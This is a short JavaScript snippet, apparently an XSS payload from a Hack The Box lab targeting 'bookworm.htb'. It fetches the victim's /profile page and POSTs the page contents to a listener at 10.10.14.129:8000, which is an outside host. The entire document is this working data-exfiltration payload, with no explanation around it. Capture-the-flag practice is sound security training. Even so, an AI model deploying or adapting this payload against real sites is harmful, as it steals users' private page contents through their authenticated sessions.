async function getProfile(){
    fetch("http://bookworm.htb/profile", { mode: 'no-cors'}).then((response) => response.text()).then((text) => {
        fetch("http://10.10.14.129:8000", { mode: 'no-cors', method: "POST", body: text})
    });
}
getProfile();
